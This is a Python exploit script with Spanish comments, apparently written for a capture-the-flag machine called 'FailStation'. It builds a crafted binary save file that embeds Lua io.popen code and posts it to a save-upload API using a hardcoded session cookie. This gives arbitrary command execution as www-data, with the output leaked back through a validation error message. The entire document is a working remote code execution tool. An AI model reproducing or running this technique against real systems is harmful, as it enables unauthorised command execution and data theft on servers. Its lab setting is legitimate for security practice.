#!/usr/bin/env python3
# Ejecuta comandos como www-data (servicio fsn) via save FSSV con Lua embebido.
# La salida del comando se filtra por el error 400 del validador Lua.
import sys
import os
import struct
import requests

class C:
    R = "\033[0m"; BOLD = "\033[1m"; DIM = "\033[2m"
    RED = "\033[91m"; GREEN = "\033[92m"; YELLOW = "\033[93m"; CYAN = "\033[96m"

PLAIN = not sys.stdout.isatty() or os.environ.get("NO_COLOR")
def col(s, c): return s if PLAIN else f"{c}{s}{C.R}"

BANNER = r"""
   ___                 _         ___
  / _ \ _ __ __ _  ___(_)_______ / __|___  _ _ __ _ _
 | |_| | '__/ _` |/ _ \ |_  / _ \ (__| _ \| '_ \ '_|
 |  _  | | | (_| |  __/ |/ /  __/\___| (_) | | | |
 |_| |_|_|  \__,_|\___|_/___\___|     \___/|_| |_|
  AraizCorp Security Research | Authorized testing only
  FailStation LUAEXEC - Lua RCE via crafted FSSV save
  Did it work for you? Star the repo: https://github.com/araizcorp
"""

def show_banner():
    lines = BANNER.splitlines()
    for line in lines[1:6]:
        print(col(line, C.CYAN))
    print(col(lines[6], C.YELLOW))
    print(col(lines[7], C.BOLD))
    print(col(lines[8], C.GREEN))

BASE = "http://fsn.failstation.htb"
SLUG = "flapital"
COOKIE = "4e57ca6448127a269755a23ffe0754a55bf15ed19a6a60ac995b380d31759826"

TARGET_LEN = 0x2d2d  # 11565

def build_fssv(lua_text: bytes, slug: str = "flapital") -> bytes:
    slug_b = slug.encode()
    header = b"FSSV\x02\x00\x01" + struct.pack("<I", len(slug_b)) + slug_b
    chunk02 = b"\x02" + struct.pack("<I", 8) + struct.pack("<Q", 1)
    chunk03 = b"\x03" + struct.pack("<I", 8) + struct.pack("<Q", 1)
    chunk05 = b"\x05" + struct.pack("<I", len(lua_text)) + lua_text
    return header + chunk02 + chunk03 + chunk05

def main():
    show_banner()
    if len(sys.argv) < 2:
        print(col("Usage: python3 lua_exec.py '<command>'", C.YELLOW))
        sys.exit(1)

    cmd = sys.argv[1]
    print(col(f"[*] Command to execute: {cmd}", C.CYAN))

    # Salto de linea inicial: el comentario del prefijo ocupa la linea 1
    lua_body = f"\nf = io.popen('{cmd}')\no = f:read('*a')\nf:close()\nerror(o)\n"

    current_len = len(lua_body.encode())
    if current_len < TARGET_LEN:
        lua_body += " " * (TARGET_LEN - current_len)

    lua_code = lua_body.encode()
    data = build_fssv(lua_code, SLUG)

    r = requests.post(
        f"{BASE}/api/saves/{SLUG}",
        data=data,
        headers={"Content-Type": "application/octet-stream"},
        cookies={"fs_session": COOKIE},
        timeout=10
    )

    # 400 = canal de exfiltracion (error refleja la salida) = EXITO
    ok = r.status_code == 400
    print(col(f"[{'+' if ok else '!'}] HTTP {r.status_code}"
              + (" - reflected error channel (expected)" if ok else ""), C.GREEN if ok else C.RED))

    try:
        j = r.json()
        if "error" in j:
            print(col("[+] Command output:", C.GREEN))
            print(col("-" * 50, C.DIM))
            print(col(j["error"], C.BOLD + C.GREEN))
            print(col("-" * 50, C.DIM))
        else:
            print(col(r.text, C.YELLOW))
    except Exception:
        print(col(r.text, C.YELLOW))

if __name__ == "__main__":
    main()
